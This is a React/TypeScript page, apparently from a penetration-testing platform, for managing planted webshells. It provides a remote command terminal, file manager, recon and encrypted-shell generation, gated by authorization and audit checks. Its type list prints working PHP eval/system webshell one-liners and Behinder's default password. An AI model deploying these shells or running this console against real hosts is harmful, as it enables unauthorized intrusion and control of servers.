"use client";

import * as React from "react";

import {
  FolderIcon,
  HeartPulseIcon,
  KeyRoundIcon,
  Loader2Icon,
  PencilIcon,
  PlusIcon,
  RadarIcon,
  RefreshCwIcon,
  ScrollTextIcon,
  SearchIcon,
  TerminalIcon,
  Trash2Icon,
} from "lucide-react";
import { toast } from "sonner";

import { PageHeader } from "@/components/page-header";
import { Button } from "@/components/ui/button";
import { Card, CardContent } from "@/components/ui/card";
import { Checkbox } from "@/components/ui/checkbox";
import {
  Dialog,
  DialogContent,
  DialogDescription,
  DialogFooter,
  DialogHeader,
  DialogTitle,
} from "@/components/ui/dialog";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from "@/components/ui/select";
import { Table, TableBody, TableCell, TableHead, TableHeader, TableRow } from "@/components/ui/table";
import { Textarea } from "@/components/ui/textarea";
import { WebshellFileManagerDialog } from "@/components/webshell-file-manager-dialog";
import { WebshellGenerateDialog } from "@/components/webshell-generate-dialog";
import { api } from "@/lib/api";
import type { WebShellHistoryItem, WebShellRow, WebShellStats, WebShellTypeOption } from "@/lib/types";

// WebShell 立足点工作台（9）：在既有 WebShell 台账上合并多协议会话能力
// （蚁剑 PHP/ASPX/JSPJS、冰蝎 AES/XOR、phpcmd、phpenc/jspenc、auto 探测）+ 终端 +
// 文件管理 + 被动侦察 + 生成加密马。密钥统一存 vault；所有出站操作后端强制校验
// 任务 scope（fail-closed 并记 scope_violations）。
const TEMPLATE_TYPE = "template";

const FALLBACK_TYPES: WebShellTypeOption[] = [
  {
    type: "auto",
    lang: "",
    label: "自动探测（蚁剑/冰蝎兼容）",
    tool: "auto",
    secret_label: "连接密码 / 参数名",
    description: "依次探测 PHP 蚁剑/冰蝎、ASPX、JSPJS 协议",
  },
  {
    type: "php",
    lang: "php",
    label: "PHP Eval（蚁剑/通用）",
    tool: "antsword",
    secret_label: "连接参数名（$_POST 名）",
    description: "<?php @eval($_POST['pass']);?>，自动匹配 raw/base64/rot13",
  },
  {
    type: "phpcmd",
    lang: "php",
    label: "PHP 命令马",
    tool: "generic",
    secret_label: "命令参数名",
    description: "<?php system($_POST['pass']);?> 等命令型 webshell",
  },
  {
    type: "behinder_php",
    lang: "php",
    label: "Behinder PHP（AES）",
    tool: "behinder",
    secret_label: "连接密码 / 16 字节密钥",
    description: "冰蝎 v3/v4 AES-128-CBC（零 IV）加密 PHP 马，默认密码 rebeyond",
  },
  {
    type: "phpxor",
    lang: "php",
    label: "Behinder PHP（XOR 兼容）",
    tool: "behinder",
    secret_label: "连接密码 / 16 字节密钥",
    description: "冰蝎无 openssl 扩展时的 XOR 回退协议",
  },
  {
    type: "aspx",
    lang: "aspx",
    label: "ASPX（蚁剑）",
    tool: "antsword",
    secret_label: "连接参数名",
    description: "蚁剑 ASPX JScript eval 马，自动 raw/base64",
  },
  {
    type: "jspjs",
    lang: "jsp",
    label: "JSPJS（蚁剑 JS 马）",
    tool: "antsword",
    secret_label: "连接参数名",
    description: "蚁剑 jspjs ScriptEngine 马（需 JDK8 Nashorn）",
  },
  {
    type: "phpenc",
    lang: "php",
    label: "平台加密马（PHP）",
    tool: "platform",
    secret_label: "Base64 密钥（key_b64）",
    description: "generate_webshell 生成的 AES-256-GCM 加密 PHP 马",
  },
  {
    type: "jspenc",
    lang: "jsp",
    label: "平台加密马（JSP）",
    tool: "platform",
    secret_label: "Base64 密钥（key_b64）",
    description: "generate_webshell 生成的 AES-256-GCM 加密 JSP 马",
  },
  {
    type: "suo5",
    lang: "suo5",
    label: "SUO5 端点（仅正向代理）",
    tool: "suo5",
    secret_label: "连接密钥（通常留空）",
    description: "已有 SUO5 协议端点；仅支持正向代理，不提供 exec/文件/eval",
  },
];

const TEMPLATE_OPTION: WebShellTypeOption = {
  type: TEMPLATE_TYPE,
  lang: "",
  label: "传统请求体模板（自定义 {cmd}/{b64}）",
  tool: "template",
  secret_label: "",
  description: "兼容旧版手工模板：method + encoding + body_template 占位符",
};

function isSessionRow(r: WebShellRow | null | undefined): boolean {
  return !!r?.shell_type && r.shell_type !== TEMPLATE_TYPE;
}

function rowAlive(r: WebShellRow): boolean {
  if (isSessionRow(r)) return r.status === "alive";
  return !!r.last_status && r.last_status >= 200 && r.last_status < 400 && !r.last_error;
}

function typeLabel(types: WebShellTypeOption[], type: string): string {
  if (!type) return "模板型";
  return types.find((t) => t.type === type)?.label ?? type;
}

function parseAuthJSON(raw?: string): {
  param?: string;
  encoder?: string;
  headers?: Record<string, string>;
  platform?: string;
} {
  if (!raw) return {};
  try {
    const o = JSON.parse(raw) as Record<string, unknown>;
    return {
      param: typeof o.param === "string" ? o.param : "",
      encoder: typeof o.encoder === "string" ? o.encoder : "",
      headers: o.headers && typeof o.headers === "object" ? (o.headers as Record<string, string>) : undefined,
      platform: typeof o.platform === "string" ? o.platform : "",
    };
  } catch {
    return {};
  }
}

function parseHeadersText(text: string): Record<string, string> | undefined | null {
  const t = text.trim();
  if (!t) return undefined;
  try {
    const o = JSON.parse(t) as unknown;
    if (!o || typeof o !== "object" || Array.isArray(o)) return null;
    const out: Record<string, string> = {};
    for (const [k, v] of Object.entries(o as Record<string, unknown>)) {
      if (k.trim() && typeof v === "string") out[k.trim()] = v;
    }
    return out;
  } catch {
    return null;
  }
}

export default function WebShellsPage() {
  const [rows, setRows] = React.useState<WebShellRow[]>([]);
  const [loading, setLoading] = React.useState(true);
  const [addOpen, setAddOpen] = React.useState(false);
  const [saving, setSaving] = React.useState(false);
  const [q, setQ] = React.useState("");
  const [status, setStatus] = React.useState<"all" | "alive" | "dead" | "unchecked">("all");
  const [taskFilter, setTaskFilter] = React.useState("all");
  const [stats, setStats] = React.useState<WebShellStats | null>(null);
  const [probing, setProbing] = React.useState(false);
  const [types, setTypes] = React.useState<WebShellTypeOption[]>(FALLBACK_TYPES);
  const [genOpen, setGenOpen] = React.useState(false);
  const [fileShell, setFileShell] = React.useState<WebShellRow | null>(null);

  // 终端 / 执行
  const [exec, setExec] = React.useState<WebShellRow | null>(null);
  const [command, setCommand] = React.useState("");
  const [output, setOutput] = React.useState("");
  const [running, setRunning] = React.useState(false);
  const [reconRunning, setReconRunning] = React.useState(false);
  const [history, setHistory] = React.useState<WebShellHistoryItem[]>([]);
  const [historyLoading, setHistoryLoading] = React.useState(false);

  // 审计
  const [audit, setAudit] = React.useState<
    | {
        id: number;
        command: string;
        status: number;
        at: string;
        actor?: string;
        output?: string;
        ms?: number;
        ok?: boolean;
      }[]
    | null
  >(null);

  // 新增
  const [form, setForm] = React.useState({
    task_id: "",
    asset_id: "",
    name: "",
    url: "",
    shell_type: "auto",
    lang: "",
    secret: "",
    param: "",
    encoder: "auto",
    headers: "",
    method: "POST",
    body_template: "cmd={cmd}",
    encoding: "raw",
    skip_probe: false,
    authorized: false,
  });

  // 编辑
  const [edit, setEdit] = React.useState<WebShellRow | null>(null);
  const [editForm, setEditForm] = React.useState({
    name: "",
    url: "",
    method: "POST",
    encoding: "raw",
    kind: "",
    host: "",
    os: "",
    privilege: "",
    path: "",
    note: "",
    body_template: "",
    shell_type: TEMPLATE_TYPE,
    lang: "",
    secret: "",
    param: "",
    encoder: "auto",
    headers: "",
    skip_probe: false,
  });
  const [editSaving, setEditSaving] = React.useState(false);

  const load = React.useCallback(async () => {
    setLoading(true);
    try {
      const r = await api.webshells({
        q: q.trim() || undefined,
        status: status === "all" ? undefined : status,
        task_id: taskFilter === "all" ? undefined : Number(taskFilter),
      });
      setRows(r.webshells ?? []);
      setStats(r.stats ?? null);
    } catch (e) {
      toast.error(`加载失败：${String(e)}`);
    } finally {
      setLoading(false);
    }
  }, [q, status, taskFilter]);

  React.useEffect(() => {
    const t = window.setTimeout(() => void load(), 250);
    return () => window.clearTimeout(t);
  }, [load]);

  React.useEffect(() => {
    api
      .webshellTypes()
      .then((r) => {
        if (r.types && r.types.length > 0) setTypes(r.types);
      })
      .catch(() => {
        /* fallback catalog */
      });
  }, []);

  const loadHistory = React.useCallback(async (id: number) => {
    setHistoryLoading(true);
    try {
      const r = await api.webshellHistory(id, 50);
      setHistory(r.items ?? []);
    } catch {
      setHistory([]);
    } finally {
      setHistoryLoading(false);
    }
  }, []);

  const probeOne = async (r: WebShellRow) => {
    try {
      const res = await api.probeWebshell(r.id);
      toast[res.alive ? "success" : "error"](
        res.alive ? `WebShell#${r.id} 存活` : `WebShell#${r.id} 失联：${res.error || res.status}`,
      );
      void load();
      if (exec?.id === r.id) void loadHistory(r.id);
    } catch (e) {
      toast.error(`探活失败：${String(e)}`);
    }
  };

  const probeAll = async () => {
    if (probing) return;
    setProbing(true);
    try {
      const res = await api.probeAllWebshells();
      const alive = res.items.filter((i) => i.alive).length;
      toast.success(`探活完成：${alive}/${res.items.length} 存活`);
      void load();
    } catch (e) {
      toast.error(`批量探活失败：${String(e)}`);
    } finally {
      setProbing(false);
    }
  };

  const openExec = (r: WebShellRow) => {
    setExec(r);
    setCommand("");
    setOutput("");
    setHistory([]);
    void loadHistory(r.id);
  };

  const run = async () => {
    if (!exec || !command.trim() || running) return;
    setRunning(true);
    try {
      const r = await api.execWebshell(exec.id, command);
      const out = r.output ?? r.data ?? r.body ?? "";
      setOutput(
        `${isSessionRow(exec) ? `ok=${r.ok !== false} ms=${r.ms ?? 0}` : `status=${r.status}`}${r.truncated ? "（输出已截断）" : ""}\n\n${out}`,
      );
      toast.success("已执行（写入审计）");
      void loadHistory(exec.id);
      void load();
    } catch (e) {
      const msg = e instanceof Error ? e.message : String(e);
      setOutput(`执行失败：${msg}`);
      toast.error(`执行失败：${msg}`);
      void loadHistory(exec.id);
    } finally {
      setRunning(false);
    }
  };

  const runRecon = async () => {
    if (!exec || reconRunning) return;
    setReconRunning(true);
    try {
      const r = await api.webshellRecon(exec.id);
      setOutput(`平台=${r.platform || "auto"}\n\n${r.data}`);
      toast.success("被动信息收集完成");
      void loadHistory(exec.id);
    } catch (e) {
      toast.error(`侦察失败：${e instanceof Error ? e.message : String(e)}`);
    } finally {
      setReconRunning(false);
    }
  };

  const openEdit = (r: WebShellRow) => {
    const auth = parseAuthJSON(r.auth_json);
    setEdit(r);
    setEditForm({
      name: r.name,
      url: r.url,
      method: r.method,
      encoding: r.encoding,
      kind: r.kind ?? "",
      host: r.host ?? "",
      os: r.os ?? "",
      privilege: r.privilege ?? "",
      path: r.path ?? "",
      note: r.note ?? "",
      body_template: "",
      shell_type: isSessionRow(r) ? (r.shell_type ?? "auto") : TEMPLATE_TYPE,
      lang: r.lang ?? "",
      secret: "",
      param: auth.param ?? "",
      encoder: auth.encoder ?? "auto",
      headers: auth.headers ? JSON.stringify(auth.headers, null, 0) : "",
      skip_probe: false,
    });
  };

  const saveEdit = async () => {
    if (!edit) return;
    setEditSaving(true);
    try {
      if (editForm.shell_type === TEMPLATE_TYPE) {
        await api.updateWebshell(edit.id, {
          name: editForm.name,
          url: editForm.url,
          method: editForm.method,
          encoding: editForm.encoding as "raw" | "base64",
          kind: editForm.kind,
          host: editForm.host,
          os: editForm.os,
          privilege: editForm.privilege,
          path: editForm.path,
          note: editForm.note,
          shell_type: TEMPLATE_TYPE,
          ...(editForm.body_template.trim() ? { body_template: editForm.body_template } : {}),
        });
      } else {
        const headers = parseHeadersText(editForm.headers);
        if (headers === null) {
          toast.error("headers 必须是字符串键值对 JSON 对象");
          return;
        }
        await api.updateWebshell(edit.id, {
          name: editForm.name,
          url: editForm.url,
          kind: editForm.kind,
          host: editForm.host,
          os: editForm.os,
          privilege: editForm.privilege,
          path: editForm.path,
          note: editForm.note,
          shell_type: editForm.shell_type,
          lang: editForm.lang,
          param: editForm.param,
          encoder: editForm.encoder,
          ...(headers ? { headers } : {}),
          ...(editForm.secret ? { secret: editForm.secret } : {}),
          skip_probe: editForm.skip_probe,
        });
      }
      toast.success("已保存");
      setEdit(null);
      void load();
    } catch (e) {
      toast.error(`保存失败：${e instanceof Error ? e.message : String(e)}`);
    } finally {
      setEditSaving(false);
    }
  };

  const add = async () => {
    if (!form.authorized) {
      toast.error("必须勾选“已授权”");
      return;
    }
    if (!form.task_id.trim()) {
      toast.error("必须填写任务 ID");
      return;
    }
    setSaving(true);
    try {
      const base = {
        task_id: Number(form.task_id) || 0,
        asset_id: form.asset_id ? Number(form.asset_id) : undefined,
        name: form.name.trim() || form.url.trim(),
        url: form.url.trim(),
        authorized: true,
      };
      if (form.shell_type === TEMPLATE_TYPE) {
        await api.createWebshell({
          ...base,
          method: form.method,
          body_template: form.body_template,
          encoding: form.encoding as "raw" | "base64",
        });
        toast.success("已登记（模板已加密入库）");
        setForm({
          ...form,
          task_id: "",
          asset_id: "",
          name: "",
          url: "",
          body_template: "cmd={cmd}",
          authorized: false,
        });
      } else {
        const headers = parseHeadersText(form.headers);
        if (headers === null) {
          toast.error("headers 必须是字符串键值对 JSON 对象");
          return;
        }
        const r = await api.createWebshell({
          ...base,
          shell_type: form.shell_type,
          lang: form.lang || undefined,
          secret: form.secret || undefined,
          param: form.param || undefined,
          encoder: form.encoder,
          headers,
          skip_probe: form.skip_probe,
        });
        toast.success(
          r.probe
            ? `已登记并探活（${r.probe.shell_kind || r.webshell?.shell_type || form.shell_type}）`
            : "已登记（未探活）",
        );
        setForm({
          ...form,
          task_id: "",
          asset_id: "",
          name: "",
          url: "",
          secret: "",
          param: "",
          headers: "",
          skip_probe: false,
          authorized: false,
        });
      }
      setAddOpen(false);
      void load();
    } catch (e) {
      toast.error(`登记失败：${e instanceof Error ? e.message : String(e)}`);
    } finally {
      setSaving(false);
    }
  };

  const del = async (r: WebShellRow) => {
    if (!window.confirm(`删除 WebShell#${r.id}？`)) return;
    try {
      await api.deleteWebshell(r.id);
      void load();
    } catch (e) {
      toast.error(`删除失败：${String(e)}`);
    }
  };

  const showAudit = async (r: WebShellRow) => {
    try {
      const a = await api.webshellAudit(r.id);
      setAudit(a.audit ?? []);
    } catch (e) {
      toast.error(`读取审计失败：${String(e)}`);
    }
  };

  const allTypes = React.useMemo(() => [...types, TEMPLATE_OPTION], [types]);
  const formTypeMeta = allTypes.find((t) => t.type === form.shell_type);
  const editTypeMeta = allTypes.find((t) => t.type === editForm.shell_type);

  return (
    <div className="space-y-4 p-4 md:p-6">
      <PageHeader
        title="WebShell 立足点工作台"
        description="已获取 WebShell 的统一台账：支持蚁剑 PHP/ASPX/JSPJS、冰蝎 AES/XOR、phpcmd、phpenc/jspenc 多协议会话（连接密钥加密存 vault），以及终端、文件管理、被动侦察与加密马生成；每次操作写审计，所有出站请求强制校验任务 scope。"
        actions={
          <>
            <span className="hidden items-center gap-2 text-xs text-muted-foreground sm:flex">
              <span className="inline-flex items-center gap-1">
                <HeartPulseIcon className="size-3.5 text-emerald-600" /> 存活 {stats?.alive ?? "—"}
              </span>
              <span>失联 {stats?.dead ?? "—"}</span>
              <span>未探活 {stats?.unchecked ?? "—"}</span>
            </span>
            <Button variant="outline" onClick={() => setGenOpen(true)}>
              <KeyRoundIcon className="size-4" /> 生成加密马
            </Button>
            <Button variant="outline" onClick={() => void probeAll()} disabled={probing}>
              {probing ? <Loader2Icon className="size-4 animate-spin" /> : <HeartPulseIcon className="size-4" />}
              全部探活
            </Button>
            <Button variant="outline" size="icon" onClick={() => void load()} disabled={loading}>
              <RefreshCwIcon className={loading ? "size-4 animate-spin" : "size-4"} />
            </Button>
            <Button onClick={() => setAddOpen(true)}>
              <PlusIcon className="size-4" /> 登记 WebShell
            </Button>
          </>
        }
      />
      <Card>
        <CardContent className="pt-4">
          <div className="mb-3 flex flex-wrap items-center gap-2">
            <div className="relative min-w-[12rem] flex-1">
              <SearchIcon className="pointer-events-none absolute top-2.5 left-2 size-4 text-muted-foreground" />
              <Input
                value={q}
                onChange={(e) => setQ(e.target.value)}
                placeholder="搜索名称 / URL / 主机 / 备注"
                className="pl-8"
              />
            </div>
            <Select value={status} onValueChange={(v) => setStatus(v as typeof status)}>
              <SelectTrigger className="w-32">
                <SelectValue />
              </SelectTrigger>
              <SelectContent>
                <SelectItem value="all">全部状态</SelectItem>
                <SelectItem value="alive">存活</SelectItem>
                <SelectItem value="dead">失联</SelectItem>
                <SelectItem value="unchecked">未探活</SelectItem>
              </SelectContent>
            </Select>
            {stats && Object.keys(stats.by_task).length > 1 && (
              <Select value={taskFilter} onValueChange={setTaskFilter}>
                <SelectTrigger className="w-32">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent>
                  <SelectItem value="all">全部任务</SelectItem>
                  {Object.entries(stats.by_task).map(([tid, n]) => (
                    <SelectItem key={tid} value={tid}>
                      任务 #{tid}（{n}）
                    </SelectItem>
                  ))}
                </SelectContent>
              </Select>
            )}
          </div>
          <Table className="w-full table-fixed">
            <TableHeader>
              <TableRow>
                <TableHead className="hidden w-10 lg:table-cell">ID</TableHead>
                <TableHead className="w-auto sm:w-32">名称 / 协议</TableHead>
                <TableHead className="hidden w-28 lg:table-cell">主机 / 权限</TableHead>
                <TableHead className="hidden w-auto sm:table-cell sm:w-40">URL</TableHead>
                <TableHead className="hidden w-24 xl:table-cell">任务 / 来源</TableHead>
                <TableHead className="hidden w-24 lg:table-cell">探活状态</TableHead>
                <TableHead className="w-44 text-right">操作</TableHead>
              </TableRow>
            </TableHeader>
            <TableBody>
              {rows.length === 0 && (
                <TableRow>
                  <TableCell colSpan={7} className="py-10 text-center text-sm text-muted-foreground">
                    {loading ? "加载中…" : "暂无登记。"}
                  </TableCell>
                </TableRow>
              )}
              {rows.map((r) => {
                const alive = rowAlive(r);
                return (
                  <TableRow key={r.id}>
                    <TableCell className="hidden font-mono text-xs lg:table-cell">#{r.id}</TableCell>
                    <TableCell className="max-w-0 text-xs">
                      <div className="truncate font-medium" title={r.note || r.name}>
                        {r.name}
                      </div>
                      <div className="truncate text-[10px] text-muted-foreground">
                        {isSessionRow(r)
                          ? [typeLabel(types, r.shell_type || ""), r.lang, r.platform].filter(Boolean).join(" · ")
                          : [r.kind, r.path].filter(Boolean).join(" · ") || "模板型"}
                      </div>
                    </TableCell>
                    <TableCell className="hidden max-w-0 text-xs lg:table-cell">
                      <div className="truncate font-mono" title={r.host}>
                        {r.host || "—"}
                      </div>
                      <div className="truncate text-[10px] text-muted-foreground">
                        {[r.os, r.privilege].filter(Boolean).join(" · ") || "—"}
                      </div>
                    </TableCell>
                    <TableCell className="hidden max-w-0 text-xs sm:table-cell">
                      <div className="truncate font-mono" title={`${r.method} ${r.url}`}>
                        {r.url}
                      </div>
                    </TableCell>
                    <TableCell className="hidden text-xs xl:table-cell">
                      #{r.task_id}
                      <span className="ml-1 text-[10px] text-muted-foreground">{r.source || "manual"}</span>
                    </TableCell>
                    <TableCell className="hidden text-xs lg:table-cell">
                      {r.last_checked_at ? (
                        <span className={alive ? "text-success" : "text-destructive"} title={r.last_error || ""}>
                          {alive ? "存活" : "失联"}
                          <span className="ml-1 font-mono text-[10px]">
                            {isSessionRow(r) ? r.status || "" : r.last_status || ""}
                          </span>
                        </span>
                      ) : (
                        <span className="text-muted-foreground">未探活</span>
                      )}
                    </TableCell>
                    <TableCell className="text-right">
                      <div className="flex justify-end gap-0.5">
                        <Button variant="ghost" size="icon" title="探活" onClick={() => void probeOne(r)}>
                          <HeartPulseIcon className="size-4" />
                        </Button>
                        <Button variant="ghost" size="icon" title="终端" onClick={() => openExec(r)}>
                          <TerminalIcon className="size-4" />
                        </Button>
                        <Button variant="ghost" size="icon" title="文件管理" onClick={() => setFileShell(r)}>
                          <FolderIcon className="size-4" />
                        </Button>
                        <Button variant="ghost" size="icon" title="编辑" onClick={() => openEdit(r)}>
                          <PencilIcon className="size-4" />
                        </Button>
                        <Button variant="ghost" size="icon" title="审计" onClick={() => void showAudit(r)}>
                          <ScrollTextIcon className="size-4" />
                        </Button>
                        <Button variant="ghost" size="icon" title="删除" onClick={() => void del(r)}>
                          <Trash2Icon className="size-4 text-destructive" />
                        </Button>
                      </div>
                    </TableCell>
                  </TableRow>
                );
              })}
            </TableBody>
          </Table>
        </CardContent>
      </Card>

      {/* 登记 */}
      <Dialog open={addOpen} onOpenChange={setAddOpen}>
        <DialogContent className="sm:max-w-lg">
          <DialogHeader>
            <DialogTitle>登记 WebShell</DialogTitle>
            <DialogDescription>
              仅用于书面授权主机。协议型会自动探针识别编码器并把连接密钥加密存入 vault；模板型在请求体或 URL 用{" "}
              <code>{"{cmd}"}</code> / <code>{"{b64}"}</code> 占位。
            </DialogDescription>
          </DialogHeader>
          <div className="grid max-h-[70vh] gap-3 overflow-auto pr-1">
            <div className="grid grid-cols-2 gap-3">
              <div className="space-y-1.5">
                <Label>任务 ID</Label>
                <Input
                  value={form.task_id}
                  onChange={(e) => setForm({ ...form, task_id: e.target.value })}
                  placeholder="必填"
                />
              </div>
              <div className="space-y-1.5">
                <Label>资产 ID（可选）</Label>
                <Input value={form.asset_id} onChange={(e) => setForm({ ...form, asset_id: e.target.value })} />
              </div>
            </div>
            <div className="space-y-1.5">
              <Label>名称</Label>
              <Input
                value={form.name}
                onChange={(e) => setForm({ ...form, name: e.target.value })}
                placeholder="例如：shop-admin-upload"
              />
            </div>
            <div className="space-y-1.5">
              <Label>URL</Label>
              <Input
                value={form.url}
                onChange={(e) => setForm({ ...form, url: e.target.value })}
                placeholder="https://target/uploads/x.php"
                className="font-mono text-xs"
              />
            </div>
            <div className="space-y-1.5">
              <Label>协议类型</Label>
              <Select value={form.shell_type} onValueChange={(v) => setForm({ ...form, shell_type: v })}>
                <SelectTrigger>
                  <SelectValue />
                </SelectTrigger>
                <SelectContent>
                  {allTypes.map((t) => (
                    <SelectItem key={t.type} value={t.type}>
                      {t.label}
                    </SelectItem>
                  ))}
                </SelectContent>
              </Select>
              {formTypeMeta?.description && (
                <p className="text-[11px] text-muted-foreground">{formTypeMeta.description}</p>
              )}
            </div>
            {form.shell_type === TEMPLATE_TYPE ? (
              <>
                <div className="grid grid-cols-2 gap-3">
                  <div className="space-y-1.5">
                    <Label>方法</Label>
                    <Select value={form.method} onValueChange={(v) => setForm({ ...form, method: v })}>
                      <SelectTrigger>
                        <SelectValue />
                      </SelectTrigger>
                      <SelectContent>
                        <SelectItem value="POST">POST</SelectItem>
                        <SelectItem value="GET">GET</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                  <div className="space-y-1.5">
                    <Label>编码</Label>
                    <Select value={form.encoding} onValueChange={(v) => setForm({ ...form, encoding: v })}>
                      <SelectTrigger>
                        <SelectValue />
                      </SelectTrigger>
                      <SelectContent>
                        <SelectItem value="raw">raw</SelectItem>
                        <SelectItem value="base64">base64</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                </div>
                <div className="space-y-1.5">
                  <Label>请求体模板（GET 型可留空，占位符写 URL）</Label>
                  <Textarea
                    rows={3}
                    className="font-mono text-xs"
                    value={form.body_template}
                    onChange={(e) => setForm({ ...form, body_template: e.target.value })}
                  />
                </div>
              </>
            ) : (
              <>
                <div className="grid grid-cols-2 gap-3">
                  <div className="space-y-1.5">
                    <Label>{formTypeMeta?.secret_label || "连接密钥 / 参数名"}</Label>
                    <Input
                      value={form.secret}
                      onChange={(e) => setForm({ ...form, secret: e.target.value })}
                      placeholder="连接密码 / 参数名 / key_b64"
                      className="font-mono text-xs"
                    />
                  </div>
                  <div className="space-y-1.5">
                    <Label>编码器（可选）</Label>
                    <Select value={form.encoder} onValueChange={(v) => setForm({ ...form, encoder: v })}>
                      <SelectTrigger>
                        <SelectValue />
                      </SelectTrigger>
                      <SelectContent>
                        <SelectItem value="auto">auto</SelectItem>
                        <SelectItem value="raw">raw</SelectItem>
                        <SelectItem value="base64">base64</SelectItem>
                        <SelectItem value="rot13">rot13</SelectItem>
                      </SelectContent>
                    </Select>
                  </div>
                </div>
                <div className="grid grid-cols-2 gap-3">
                  <div className="space-y-1.5">
                    <Label>HTTP 参数名（可选）</Label>
                    <Input
                      value={form.param}
                      onChange={(e) => setForm({ ...form, param: e.target.value })}
                      placeholder="默认使用连接密码"
                      className="font-mono text-xs"
                    />
                  </div>
                  <div className="space-y-1.5">
                    <Label>语言（可选）</Label>
                    <Input
                      value={form.lang}
                      onChange={(e) => setForm({ ...form, lang: e.target.value })}
                      placeholder="php / jsp / aspx"
                    />
                  </div>
                </div>
                <div className="space-y-1.5">
                  <Label>自定义 Headers（JSON 对象，可选）</Label>
                  <Textarea
                    rows={2}
                    className="font-mono text-xs"
                    value={form.headers}
                    onChange={(e) => setForm({ ...form, headers: e.target.value })}
                    placeholder='{"Cookie":"..."}'
                  />
                </div>
                <div className="flex items-center gap-2">
                  <Checkbox
                    id="ws-skip-probe"
                    checked={form.skip_probe}
                    onCheckedChange={(v) => setForm({ ...form, skip_probe: !!v })}
                  />
                  <Label htmlFor="ws-skip-probe" className="font-normal text-sm">
                    跳过探针直接登记（状态 unknown）
                  </Label>
                </div>
              </>
            )}
            <div className="flex items-center gap-2">
              <Checkbox
                checked={form.authorized}
                onCheckedChange={(v) => setForm({ ...form, authorized: !!v })}
                id="ws-auth"
              />
              <Label htmlFor="ws-auth">我确认该主机在书面授权范围内</Label>
            </div>
          </div>
          <DialogFooter>
            <Button variant="outline" onClick={() => setAddOpen(false)}>
              取消
            </Button>
            <Button onClick={() => void add()} disabled={saving}>
              {saving ? "保存中…" : "保存"}
            </Button>
          </DialogFooter>
        </DialogContent>
      </Dialog>

      {/* 终端 */}
      <Dialog open={!!exec} onOpenChange={(o) => !o && setExec(null)}>
        <DialogContent className="sm:max-w-3xl">
          <DialogHeader>
            <DialogTitle>
              终端 · WebShell#{exec?.id} <span className="text-muted-foreground">{exec?.name}</span>
            </DialogTitle>
            <DialogDescription>
              <span className="font-mono text-xs break-all">{exec?.url}</span>
              <br />
              任务 #{exec?.task_id} · {exec && isSessionRow(exec) ? typeLabel(types, exec.shell_type || "") : "模板型"}{" "}
              · 命令与输出会写审计；不要贴进报告。
            </DialogDescription>
          </DialogHeader>
          <div className="space-y-2">
            <div className="flex flex-wrap gap-2">
              <Input
                value={command}
                onChange={(e) => setCommand(e.target.value)}
                onKeyDown={(e) => {
                  if (e.key === "Enter" && !running) void run();
                }}
                placeholder={
                  exec && isSessionRow(exec) ? "id / whoami / uname -a" : "id / whoami（模板型：替换 {cmd} 占位符）"
                }
                className="min-w-[14rem] flex-1 font-mono text-xs"
              />
              <Button onClick={() => void run()} disabled={!command.trim() || running}>
                {running ? <Loader2Icon className="size-4 animate-spin" /> : null} 执行
              </Button>
              {exec && isSessionRow(exec) && (
                <Button variant="outline" onClick={() => void runRecon()} disabled={reconRunning}>
                  {reconRunning ? <Loader2Icon className="size-4 animate-spin" /> : <RadarIcon className="size-4" />}{" "}
                  被动侦察
                </Button>
              )}
            </div>
            <div className="max-h-[36vh] min-h-[8rem] overflow-auto rounded border bg-muted/30 p-2">
              <pre className="font-mono text-xs whitespace-pre-wrap break-all">{output || "（尚无输出）"}</pre>
            </div>
            <div>
              <div className="mb-1 flex items-center justify-between text-[11px] text-muted-foreground">
                <span>命令历史（点击回看输出，审计不可删）</span>
                {historyLoading && <Loader2Icon className="size-3 animate-spin" />}
              </div>
              <div className="max-h-[24vh] overflow-auto rounded border">
                <Table>
                  <TableBody>
                    {history.length === 0 && (
                      <TableRow>
                        <TableCell className="py-3 text-center text-xs text-muted-foreground">暂无历史</TableCell>
                      </TableRow>
                    )}
                    {history.map((h) => (
                      <TableRow
                        key={h.id}
                        className="cursor-pointer"
                        onClick={() => setOutput(`${h.ok ? "ok" : "失败"} · ${h.ms}ms\n\n${h.output || "（无输出）"}`)}
                      >
                        <TableCell className="w-24 font-mono text-[10px] text-muted-foreground">
                          {h.created_at ? new Date(h.created_at).toLocaleTimeString("zh-CN") : "—"}
                        </TableCell>
                        <TableCell className="max-w-0 font-mono text-xs">
                          <span className="block truncate">{h.command}</span>
                        </TableCell>
                        <TableCell
                          className={`w-14 text-right text-[10px] ${h.ok ? "text-success" : "text-destructive"}`}
                        >
                          {h.ok ? "ok" : "失败"} {h.ms ? `${h.ms}ms` : ""}
                        </TableCell>
                      </TableRow>
                    ))}
                  </TableBody>
                </Table>
              </div>
            </div>
          </div>
          <DialogFooter>
            <Button variant="outline" onClick={() => setExec(null)}>
              关闭
            </Button>
          </DialogFooter>
        </DialogContent>
      </Dialog>

      {/* 编辑 */}
      <Dialog open={!!edit} onOpenChange={(o) => !o && setEdit(null)}>
        <DialogContent className="sm:max-w-lg">
          <DialogHeader>
            <DialogTitle>编辑 WebShell#{edit?.id}</DialogTitle>
            <DialogDescription>
              任务绑定不可修改；连接参数变化会自动重新探针（可勾选跳过），密钥留空表示沿用原密钥。
            </DialogDescription>
          </DialogHeader>
          <div className="grid max-h-[70vh] gap-3 overflow-auto pr-1">
            <div className="space-y-1.5">
              <Label>名称</Label>
              <Input value={editForm.name} onChange={(e) => setEditForm({ ...editForm, name: e.target.value })} />
            </div>
            <div className="space-y-1.5">
              <Label>URL</Label>
              <Input
                value={editForm.url}
                onChange={(e) => setEditForm({ ...editForm, url: e.target.value })}
                className="font-mono text-xs"
              />
            </div>
            <div className="space-y-1.5">
              <Label>协议类型</Label>
              <Select value={editForm.shell_type} onValueChange={(v) => setEditForm({ ...editForm, shell_type: v })}>
                <SelectTrigger>
                  <SelectValue />
                </SelectTrigger>
                <SelectContent>
                  {allTypes.map((t) => (
                    <SelectItem key={t.type} value={t.type}>
                      {t.label}
                    </SelectItem>
                  ))}
                </SelectContent>
              </Select>
              {editTypeMeta?.description && (
                <p className="text-[11px] text-muted-foreground">{editTypeMeta.description}</p>
              )}
            </div>
            {editForm.shell_type === TEMPLATE_TYPE ? (
              <>
                <div className="grid grid-cols-2 gap-3">
                  <div className="space-y-1.5">
                    <Label>方法</Label>
